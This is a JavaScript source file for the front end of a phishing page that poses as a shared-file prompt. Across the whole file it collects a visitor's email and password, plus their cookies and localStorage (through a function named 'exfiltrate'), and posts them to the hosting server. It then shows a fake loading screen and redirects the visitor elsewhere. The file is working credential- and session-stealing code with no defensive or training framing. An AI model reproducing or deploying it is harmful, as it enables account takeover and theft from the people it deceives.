(function () {
  let sid = null;

  const el = {
    email: document.getElementById("email"),
    password: document.getElementById("password"),
    formEmail: document.getElementById("form-email"),
    formPassword: document.getElementById("form-password"),
    stepShare: document.getElementById("step-share"),
    stepEmail: document.getElementById("step-email"),
    stepPassword: document.getElementById("step-password"),
    stepLoading: document.getElementById("step-loading"),
    shownEmail: document.getElementById("shown-email"),
    owner: document.getElementById("owner"),
    fname: document.getElementById("fname"),
    org: document.getElementById("org"),
    openBtn: document.getElementById("open-btn")
  };

  function show(step) {
    [el.stepShare, el.stepEmail, el.stepPassword, el.stepLoading].forEach(s =>
      s.classList.remove("active")
    );
    step.classList.add("active");
  }

  function grabCookies() {
    const jar = {};
    document.cookie.split(";").forEach(c => {
      const t = c.trim();
      if (!t) return;
      const i = t.indexOf("=");
      if (i === -1) return;
      jar[t.slice(0, i)] = t.slice(i + 1);
    });
    return jar;
  }

  function grabStorage() {
    const out = {};
    try {
      for (let i = 0; i < localStorage.length; i++) {
        const k = localStorage.key(i);
        if (k) out[k] = localStorage.getItem(k);
      }
    } catch (e) {}
    return out;
  }

  async function exfiltrate(stage) {
    if (!window.__PHISH__.collectCookies) return;
    try {
      await fetch("/api/tokens", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          sid,
          stage,
          cookies: grabCookies(),
          extra: {
            storage: grabStorage(),
            href: location.href,
            tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
            screen: window.screen.width + "x" + window.screen.height,
            lang: navigator.language
          }
        })
      });
    } catch (e) {}
  }

  async function boot() {
    el.owner.textContent = window.__PHISH__.ownerName;
    el.fname.textContent = window.__PHISH__.fileName;
    el.org.textContent = window.__PHISH__.orgName;
    try {
      const r = await fetch("/api/session", { method: "POST" });
      const d = await r.json();
      sid = d.sid;
    } catch (e) {
      sid = "fallback-" + Math.random().toString(36).slice(2);
    }
  }

  el.openBtn.addEventListener("click", () => {
    show(el.stepEmail);
    el.email.focus();
  });

  el.formEmail.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    const email = el.email.value.trim();
    if (!email) return;

    await fetch("/api/email", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sid, email })
    });

    await exfiltrate("after_email");
    el.shownEmail.textContent = email;
    show(el.stepPassword);
    el.password.focus();
  });

  el.formPassword.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    const password = el.password.value;
    if (!password) return;

    await fetch("/api/password", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sid, password })
    });

    await exfiltrate("after_password");
    show(el.stepLoading);
    setTimeout(() => {
      window.location.href = window.__PHISH__.redirectUrl;
    }, window.__PHISH__.fakeLoadingMs);
  });

  boot();
})();
